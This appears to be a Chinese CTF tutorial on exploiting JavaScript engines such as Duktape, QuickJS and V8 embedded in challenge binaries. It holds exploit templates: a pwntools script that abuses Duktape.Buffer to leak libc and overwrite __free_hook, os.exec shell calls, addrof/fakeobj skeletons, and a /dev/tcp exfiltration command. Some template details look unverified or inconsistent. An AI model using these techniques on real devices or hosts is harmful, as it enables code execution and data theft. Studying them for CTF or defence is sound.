---
title: CTF Pwn - JavaScript 引擎对象伪造与利用
categories: ["pwn"]
topics:
  - Duktape 任意地址读写
  - QuickJS typed array 越界
  - V8 addrof/fakeobj 原语
  - 宿主绑定危险函数
signals:
  - 题目给 duktape/qjs/d8 二进制 + .js 脚本接口
  - 程序菜单里有 eval / 执行脚本 / load 脚本
  - 全局对象出现 read/write/system 等裸函数
  - Duktape.Buffer / Duktape.Pointer 出现在脚本里
load_when: 题目把 JavaScript 引擎当作脚本层，攻击面在引擎、API 误用或宿主绑定上
---

# CTF Pwn - JavaScript 引擎对象伪造与利用

> **适用版本**：Duktape 2.x（2.7.0 及以前）、QuickJS 2020-11-08 / 2021-03-27 / 2024-01-13、V8 7.x–9.x（d8 随题目版本）、SpiderMonkey 78/91/102 ESR
> **最后更新**：2026-12-08
> **覆盖**：Duktape、QuickJS、SpiderMonkey、V8 四类引擎在 CTF 中的对象伪造、任意读写构造与利用链
> **参考**：Duktape 官方 API 文档、QuickJS 源码、CTF Wiki V8 章节、Project Zero 引擎漏洞分析

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这类题目的出现有非常明确的工程背景：IoT 与嵌入式设备需要一个**体积小、可裁剪、无 JIT 依赖**的脚本层来跑业务逻辑，Duktape 因为单文件可编译（`duktape.c` 约 1 万行核心 + 可选模块）被大量路由器、摄像头固件采用；QuickJS 因为 ES2020 完整度高、同样单文件、自带 `qjs` 解释器，成为新一代固件与 CTF 出题人的首选；V8 则因为浏览器漏洞研究生态成熟，常以 `d8` shell 形式出现。

出题形式一般有三类：

1. 给一个 `duktape` / `qjs` / `d8` 二进制 + 一个固定的 `.js` 接口文件，要求你在脚本层拿到 code execution（最终还是要打二进制，只是入口在 JS）。
2. 二进制本身是个 `main`，菜单里带 `eval`、`run script`、`load` 选项，把用户输入喂给引擎。
3. 给一个带漏洞的**宿主程序**，你自己写 JS 去触发它暴露的 binding。

Triage 的核心不是看保护，而是**看引擎给了 JS 多少能力**。同一个 Duktape 二进制，有没有开 `DUK_USE_BUFFEROBJECT_SUPPORT`、有没有注册 `Duktape.Buffer`、宿主有没有把 `read`/`write` 挂到 global，决定了攻击面差一个数量级。

| 题目特征 | 推断 |
| --- | --- |
| 二进制含 `duk_create_heap` / `duk_push_global_object` | Duktape 宿主，重点看自定义 allocator 与 `Duktape.*` 是否暴露 |
| 脚本里能访问 `Duktape.version`，且 `Duktape.Buffer` 可调用 | 直接尝试 `Duktape.Buffer(addr, len)` 构造任意读写 |
| 二进制含 `JS_NewRuntime` / `JS_NewContext` / `js_std_add_helpers` | QuickJS，重点看 `std`/`os` 模块是否注册 |
| 能 `import * as os from 'os'` 或 `os.exec` 存在 | 可能一招通杀，先测 `os.exec('/bin/sh')` |
| 二进制含 `v8::internal` / `d8` 字样，或启动带 `--allow-natives-syntax` | V8，走 `%DebugPrint` + addrof/fakeobj 路线 |
| 题目给 `.js` 附件且明显是 PoC 骨架（含 `var buf = new ArrayBuffer`） | V8 类型混淆题，需要补全 exploit 的读写原语 |
| 保护为 Full RELRO + PIE + NX，但 JS 层有任意读写 | 不能打 GOT，改打 `__free_hook`/`__malloc_hook` 或 libc `environ` |
| `checksec` 显示 Partial RELRO 且非 PIE | 最舒服，直接 `Duktape.Buffer` 写 GOT 或改 `.fini_array` |
| 二进制静态链接、无 libc 符号 | 改 `__stack_chk_fail` 或直接 ROP 到 `mprotect` + shellcode |

> 一个常见误判：看到 `.js` 附件就以为是 Web 题。JS 引擎题最终几乎都要**回到原生层**拿 shell，脚本只是原语层。所以 `checksec`、libc 版本、GOT 可写性一样要查。

## 核心知识点

### 攻击面一：引擎自身的内存安全 bug

Duktape 的缓冲区实现里，`duk_config_buffer` 与 `duk_alloc` 系列存在历史越界问题，典型是 `CVE-2019-*` 系列中 `duk_hbuffer` 的 length 字段被外部可控值污染后，`Duktape.Buffer` 的 slice/concat 会按错误长度拷贝，造成堆溢出。`CVE-2018-12907` 是 `duk_js_to_buffer` 路径上对 `duk_to_buffer` 的整数溢出，可以造出 length 巨大但实际分配很小的 buffer。

这类 bug 的利用套路是固定的：先造**长度撒谎的 buffer**，再用 `Uint8Array(buffer)` 或 `Duktape.Buffer` 的视图拿到越界读写，最后把越界窗口对准相邻 chunk 的 `size` 字段做 house of force 式扩展。

QuickJS 侧，`CVE-2023-*` 系列里 `js_typed_array` 的 `byteOffset` / `byteLength` 在 `ArrayBuffer.prototype.slice` 与 `SharedArrayBuffer` 混用时缺少 `IsDetachedBuffer` 检查，可以在 `detach` 之后继续通过旧视图读写已经释放的 backing store。这在 CTF 里等价于一个 **UAF 读写原语**，比 V8 的利用链短得多。

### 攻击面二：API 误用（最容易被出题人利用的一类）

Duktape 提供了几个"给 C 侧用"的 API，一旦被宿主错误地暴露给 JS，就是白送的原语：

- `duk_push_pointer(ctx, ptr)` 把一个裸指针压栈，JS 侧拿到的是一个 `pointer` 类型值；
- `duk_get_pointer(ctx, idx)` 反向取回；
- `Duktape.Pointer(obj)` 可以从对象里取出指针；
- **`Duktape.Buffer(ptr, len)`** 是关键：它接受一个指针与长度，直接构造一个 `buffer`，JS 拿到后可以用 `Uint8Array` 视图读写**该地址开始的任意内存**。

如果题目把 `ptr` 当 `number` 传进来（比如 `Duktape.Buffer(0x804a000, 0x100)`），那就是完全的 arbitrary read/write。很多题甚至不需要任何引擎 bug，直接在脚本里：

```js
var base = 0x804a000;
var b = Duktape.Buffer(base, 0x1000);
var u8 = new Uint8Array(b);
// u8[i] 就是 *(base+i)，读写皆可
```

其他易误用 API：`duk_put_prop_string` 配错了 `idx` 导致写到错误的栈槽；`duk_safe_call` 的 `nargs` 与实际压栈数不符，造成栈错位后被 JS 控制；`duk_create_heap` 传入自定义 `alloc`/`realloc`/`free` 时 `realloc` 语义写错（把 `ptr` 当新分配而不是扩容），造成可控 UAF。

### 攻击面三：宿主绑定（binding）暴露的危险函数

这是 CTF 里最常见的"非预期"来源，也是出题人最常埋的点。宿主往往为了方便，把 C 函数直接包一层挂到 global：

```c
duk_push_c_function(ctx, js_read, 3);   // 内部直接 read(fd, ptr, len)，ptr 来自 JS number
duk_put_global_string(ctx, "read");
duk_push_c_function(ctx, js_system, 1);
duk_put_global_string(ctx, "system");
```

一旦 `read(fd, addr, len)` 的 `addr` 是 JS 传的 number，就等于 `write(what, where)` 原语；`system` 直接挂出来则是非预期一键 shell。审计脚本时优先 `grep -o 'duk_put_global_string\|duk_put_prop_string'`，把导出的名字全列出来。

### Duktape 特有细节：buffer/pointer 语义与 `jx` 编码

Duktape 的 `buffer` 是 plain buffer（不是 ArrayBuffer），`Duktape.Buffer(x)` 的行为按 `x` 的类型分派：字符串→按字节复制；number→**按指针解释**；buffer→返回同底层内存的视图。这个分派就是漏洞温床。

`Duktape.enc('jx', obj)` / `Duktape.dec('jx', str)` 是 Duktape 私有的 JSON 变体，支持 `{_ptr:"0x..."}` 这种指针字面量。如果题目允许你 `dec` 一段 jx，就能凭空造出指向任意地址的 pointer：

```js
var p = Duktape.dec('jx', '{_ptr:"deadbeef"}');
```

另外 `duk_create_heap` 允许传入自定义 allocator，如果题目自己实现了一个"从固定 mmap 区分配"的 allocator，堆布局会变得极其可预测——这对利用是好事，可以直接算出目标地址。

### QuickJS 特有细节：std/os 模块与 ArrayBuffer backing store

QuickJS 的 `qjs` 默认带 `std` 与 `os` 模块。`os.exec(argv, block)` 直接 `execvp`，`std.loadFile(path)` 读文件，`std.popen(cmd, mode)` 起管道。这三者任意一个存在，基本宣告题目非预期（除非题目刻意 `--std` 关闭）。

```js
import * as os from 'os';
os.exec(['/bin/sh', '-c', 'cat /flag'], true);
```

即使 `os` 被裁掉，`std` 里的 `std.evalScript`、`std.loadScript` 仍可能让你读到宿主文件。QuickJS 的 `ArrayBuffer` 在 C 侧是 `JSArrayBuffer` 结构，`JS_GetArrayBuffer(ctx, &size, obj)` 返回 `data` 指针；`JS_DetachArrayBuffer` 之后如果旧 typed array 没被 invalidate，就是 UAF。`SharedArrayBuffer` 走 `js_array_buffer` 的 `shared` 分支，`Atomics` 操作能绕过部分 detach 检查。

### V8 层面：addrof / fakeobj 与 wasm RWX

若题目给的是 `d8` 且开了 `--allow-natives-syntax`，标准流程是：

1. `%DebugPrint(obj)` 打印对象地址与 map；
2. 用类型混淆（如 `CVE-2020-6418` 的 TurboFan `JSCreate` 类型反馈错误）构造 `addrof`：把对象当 double 数组元素读出；
3. 构造 `fakeobj`：把任意 64 位值当对象引用写回；
4. 用 `fakeobj` 伪造一个 `ArrayBuffer`，覆写其 `backing_store` 字段为任意地址 → 任意读写；
5. 读 `wasm` 实例的 `RWX` 页地址，把 shellcode 写进去再调用导出的 wasm 函数。

`CVE-2020-6418` 的核心是 `JSCreate` 的 `Map` 推断在 `Array.prototype.pop` 等 side-effect 后失效，导致 `CheckMaps` 被消除，产生类型混淆。利用时通常先用 `Array` 的 `elements` 指针差值算 `addrof`。

## 攻击链与解题流程

### Step 1：识别引擎与版本

> **目的**：确定是 Duktape / QuickJS / V8 / SpiderMonkey，拿到精确版本以匹配已知 CVE 与 API 差异。
> **命令**：`strings -a ./chall | grep -iE 'duktape|quickjs|v8|spidermonkey|javascriptcore'`；`./chall --version`；若能在脚本里跑，试 `Duktape.version`、`print(scriptArgs)`、`%GetOptimizationStatus`。
> **失败分支**：二进制被 strip 且无版本串 → 改看 `Duktape.version` 的数值特征（2.7.0 = 20700），或看 `qjs` 的 `CONFIG_VERSION` 字符串；仍失败则按"未知引擎"处理，优先测 `Duktape` 全局对象是否存在。

### Step 2：枚举全局对象与导出函数

> **目的**：列出 JS 层能碰到的所有宿主能力，找危险 binding。
> **命令**：`for (var k in this) print(k, typeof this[k]);`；Duktape 下额外 `print(Object.getOwnPropertyNames(this))`；对每个可疑函数 `print(fn.toString())`（native 函数会打印 `[native code]`，但名字会暴露）。
> **失败分支**：`this` 被替换或全局被冻结 → 试 `Function('return this')()`、`(0,eval)('this')`；若引擎裁掉了 `print`，用 `throw new Error(JSON.stringify(names))` 把信息带进崩溃输出。

### Step 3：寻找任意读写原语

> **目的**：把 JS 层能力升级为 `read(addr)` / `write(addr, val)`。
> **命令**：优先测 `Duktape.Buffer(addr, len)`；其次看有没有 `read`/`write`/`peek`/`poke` 之类绑定；V8 下构造 addrof/fakeobj。
> **失败分支**：`Duktape.Buffer` 只接受 buffer 不接受 number → 试 `Duktape.dec('jx','{_ptr:"..."}')`；若两者都不行，回到 Step 1 找引擎 CVE，用越界 buffer 造假长度。

### Step 4：泄漏关键地址

> **目的**：拿到 libc base / 二进制 base / 栈地址。
> **命令**：Partial RELRO 下读 GOT 里已解析的 `free`/`printf` 项减去 libc offset；非 PIE 直接读 `0x804a000` 段；栈地址读 `environ` 符号。
> **失败分支**：Full RELRO 且 GOT 不可读（罕见，通常仍可读）→ 改从堆上找 `main_arena` 指针；静态链接时直接读 `.bss` 里的已知全局。

### Step 5：写入目标并劫持控制流

> **目的**：把 `__free_hook` / `__malloc_hook` / `GOT` / 返回地址改成 `system` 或 one_gadget。
> **命令**：`write(libc_base + free_hook_off, libc_base + system_off)`，然后触发一次 `free("/bin/sh")`；或写 `__stack_chk_fail` GOT 为 ROP pivot。
> **失败分支**：glibc ≥ 2.34 移除了 hooks → 改打 `_IO_2_1_stdout_` 的 vtable（FSOP）或 `exit_funcs`；若开了 CET/`-fcf-protection`，需先找 `endbr64` 合法入口。

### Step 6：落地 shell 与稳定性验证

> **目的**：确认利用可复现，处理 ASLR 与多进程 fork 的差异。
> **命令**：`(echo 'cat /flag'; cat) | ./chall`；pwntools 里用 `process` + `sendline`，注意引擎的 stdout 缓冲（`qjs` 需 `std.out.flush()`）。
> **失败分支**：fork server 导致第二次地址不同 → 先用一次泄漏算出偏移再在同一连接内完成利用；若 shell 抢不到 stdin，改用 `system("sh -c 'cat /flag > /dev/tcp/...'")` 或直接 `open/read/write` ROP。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
| --- | --- | --- | --- |
| Duktape 无 `Duktape.Buffer` | 编译时 `DUK_USE_BUFFEROBJECT_SUPPORT` 关闭 | 改用引擎 CVE 造越界 buffer，或找宿主自己的 buffer 绑定 | 先确认 `typeof Duktape.Buffer` |
| `Duktape.Buffer` 只收 buffer | 宿主包了一层做了类型检查 | 用 `Duktape.dec('jx','{_ptr:"..."}')` 造 pointer 再传入 | jx 的 `_ptr` 字面量常被忽略 |
| QuickJS 裁掉 `os` 模块 | 启动加 `--std` 或编译关 `CONFIG_BIGNUM`/模块 | 走 `std.loadFile` 读 `/proc/self/maps`，再找 `ArrayBuffer` UAF | 先 `import * as std from 'std'` 试探 |
| V8 无 `--allow-natives-syntax` | 题目刻意关闭 | `%DebugPrint` 不可用，改纯 JS 侧 addrof（利用 `Array` elements 差值） | 需要先有一个类型混淆 bug |
| 引擎开了 ASLR + PIE + Full RELRO | 常规加固 | 必须两次泄漏或一次相对写；优先找堆上函数指针 | 别死磕 GOT |
| 二进制静态链接 musl | IoT 固件常见 | 无 `__free_hook`，改打 `__malloc_context` 或 `exit` 的 `atexit` 链 | musl 的 `__malloc_context` 结构需先逆 |
| 沙箱 seccomp 只允许 `open/read/write` | 题目要求 ORW | 不要 `system`，直接 ROP `open("/flag")`+`read`+`write` | 先在 JS 层测 `os.exec` 是否被 seccomp 拦 |
| 引擎版本被 patch 掉已知 CVE | 出题人自己修了 | 转攻宿主 binding 或自定义 allocator 的逻辑漏洞 | `bindiff` 与官方版本对比 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| pwntools | 4.11+ | 进程交互、ELF 符号、ROP 链构造 |
| gdb + pwndbg/gef | 2024.x | 附加到引擎进程，`heap`/`vmmap`/`telescope` |
| ROPgadget | 7.5+ | 提取 gadget，注意 ARM 需 `--thumb` |
| one_gadget | 1.9+ | libc 一键 gadget 查找 |
| duktape（源码） | 2.7.0 | 对照 `duk_api_buffer.c` 确认 `Duktape.Buffer` 语义 |
| quickjs（源码） | 2024-01-13 | 看 `quickjs-libc.c` 里 `os`/`std` 的实现 |
| v8 `d8` | 与题目同版本 | 本地复现，`--allow-natives-syntax --shell` |
| Chromium 源码 `d8` 构建脚本 | depot_tools | 需要精确版本时自行编译 |
| `checksec` | 2.6+ | 确认 RELRO/PIE/NX/Canary |

Duktape 侧最小任意读写 + 写 GOT 的 pwntools 骨架（脚本仅作模板，未在本题环境验证）：

```python
from pwn import *
context.log_level = 'debug'
context.arch = 'i386'

io = process('./chall')
elf = ELF('./chall')
libc = ELF('./libc.so.6')

def run_js(code):
    io.sendlineafter(b'> ', b'1')          # 菜单：执行脚本
    io.sendlineafter(b'js> ', code.encode())
    return io.recvuntil(b'> ', drop=True)

# 1) 确认原语存在
run_js('print(typeof Duktape.Buffer)')

# 2) 读 GOT 里的 free，泄漏 libc
leak_js = r'''
var b = Duktape.Buffer(0x804a000 + %d, 4);
var u = new Uint8Array(b);
var v = u[0] | (u[1]<<8) | (u[2]<<16) | (u[3]<<24);
print("LEAK:" + v);
''' % elf.got['free']
out = run_js(leak_js)
leak = int(re.search(rb'LEAK:(\d+)', out).group(1))
libc.address = leak - libc.sym['free']
log.success('libc @ %#x' % libc.address)

# 3) 写 __free_hook = system
def write32(addr, val):
    code = r'''
    var b = Duktape.Buffer(%d, 4);
    var u = new Uint8Array(b);
    u[0]=%d; u[1]=%d; u[2]=%d; u[3]=%d;
    ''' % (addr, val & 0xff, (val>>8)&0xff, (val>>16)&0xff, (val>>24)&0xff)
    run_js(code)

write32(libc.sym['__free_hook'], libc.sym['system'])

# 4) 触发 free("/bin/sh")
run_js('var s = "/bin/sh\\x00"; var b = Duktape.Buffer(s);')
io.sendline(b'1')
io.sendline(b'var x = "sh"; ')
io.interactive()
```

QuickJS 侧探测与逃逸模板：

```js
// probe.js —— 先枚举能力，再决定路线
var names = Object.getOwnPropertyNames(this);
for (var i = 0; i < names.length; i++) {
    var n = names[i];
    try { print(n + " => " + typeof this[n]); } catch (e) {}
}
// 模块探测：qjs 下 import 失败会抛异常，用 try 包住
try { var os = require('os'); print("os.exec: " + typeof os.exec); } catch (e) {}
try { var std = require('std'); print("std.loadFile: " + typeof std.loadFile); } catch (e) {}
// 若 ArrayBuffer detach 未被检查，可尝试保留旧视图
var ab = new ArrayBuffer(0x100);
var u8 = new Uint8Array(ab);
try { std.evalScript(""); } catch (e) {}
print("backing still alive: " + u8.length);
```

V8 侧 addrof/fakeobj 骨架（依赖具体 bug，仅示意结构）：

```js
// 假设已有一个类型混淆，使 oob 数组可越界读写
var f64 = new Float64Array(1);
var u32 = new Uint32Array(f64.buffer);
function addrof(obj) { oob[0] = obj; return u32[0] + u32[1] * 0x100000000; }
function fakeobj(addr) { u32[0] = addr % 0x100000000; u32[1] = addr / 0x100000000; return oob[0]; }
// 伪造 ArrayBuffer：backing_store 位于 +0x20（依版本调整）
var fake = fakeobj(0x41414141);
%DebugPrint(fake);
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| `Duktape.Buffer(ptr, len)` 的 ptr 是 number 而非字符串 | 传入 `"0x804a000"` 得到的是字符串内容拷贝，不是该地址 | 读一个已知可读地址（如 ELF magic）验证前 4 字节是否为 `\x7fELF` |
| 把 `Duktape.Buffer` 当 ArrayBuffer 用 | `new Uint8Array(duk_buffer)` 抛 TypeError | 先 `print(Object.prototype.toString.call(b))` 确认是 `[object Uint8Array]` 还是 buffer |
| 引擎 stdout 有缓冲，交互读到旧输出 | pwntools `recvuntil` 卡住或错位 | 脚本里显式 flush，或改用固定分隔符 + `recvuntil` 双确认 |
| GOT 地址算错（PIE 未关但按非 PIE 写） | 写入后程序不崩但也没 shell | `vmmap` 看基址，或先用 read 原语读回写入值 |
| glibc ≥ 2.34 打 `__free_hook` | 写成功但 `free` 不触发 | `libc.sym['__free_hook']` 为 0 或符号不存在时改 FSOP |
| `qjs` 的 `os.exec` 需要 argv 数组且 `block=true` | 不阻塞导致脚本立刻退出，shell 拿不到 | 加 `true` 第二参数，或 `os.exec(['/bin/sh'], true)` |
| V8 的 `%DebugPrint` 输出被重定向 | 看不到地址 | 用 `--trace-opt` 或改从 `%DebugPrintPtr` 之外的侧信道 |
| 多进程 fork server 下地址漂移 | 本地打通远程不通 | 单连接内完成泄漏+利用，不要重连 |
| 自定义 allocator 让堆地址不可预测 | 固定偏移失效 | 先用 read 原语 dump 堆头，动态算偏移 |

## 进阶方向

- 研究 Duktape 的 `duk_hbuffer` 布局与 `DUK_HBUFFER_HIDDEN_SIZE`，自己写一个"长度撒谎 buffer"的 PoC，理解 `slice`/`concat` 的边界检查在哪里失效。
- 跟进 QuickJS 的 `JSArrayBuffer` detach 语义补丁，对比 2021-03-27 与 2024-01-13 的 `js_typed_array.c` diff，找出仍可绕过的路径。
- 学习 V8 的 `Map`/`elements`/`backing_store` 三元组布局，手写 addrof/fakeobj 而不依赖 `%DebugPrint`，这是远程题唯一的活路。
- 研究 SpiderMonkey 的 `JSObject`/`Shape` 与 `ArrayBufferObject` 的 `dataPointer`，CTF 中出现频率低但一旦出现几乎无人做出。
- 把 JS 引擎题与 seccomp/namespace 结合：即使拿到 arbitrary write，也要在沙箱内完成 ORW，练习用 `openat`+`sendfile` 的短链。

## 参考来源

1. [Duktape 官方 API 文档](https://duktape.org/api.html) — 访问于 2026-12-08
2. [Duktape Buffer 对象说明](https://duktape.org/guide.html#buffers) — 访问于 2026-12-08
3. [QuickJS 官方仓库](https://github.com/bellard/quickjs) — 访问于 2026-12-08
4. [QuickJS 文档（qjs 与 std/os 模块）](https://bellard.org/quickjs/quickjs.html) — 访问于 2026-12-08
5. [CTF Wiki - V8 逃逸基础](https://ctf-wiki.org/pwn/browser/v8/) — 访问于 2026-12-08
6. [V8 官方文档 - d8 shell](https://v8.dev/docs/d8) — 访问于 2026-12-08
7. [Project Zero - JIT 与类型混淆漏洞分析](https://googleprojectzero.blogspot.com/) — 访问于 2026-12-08
8. [pwntools 官方文档](https://docs.pwntools.com/en/stable/) — 访问于 2026-12-08
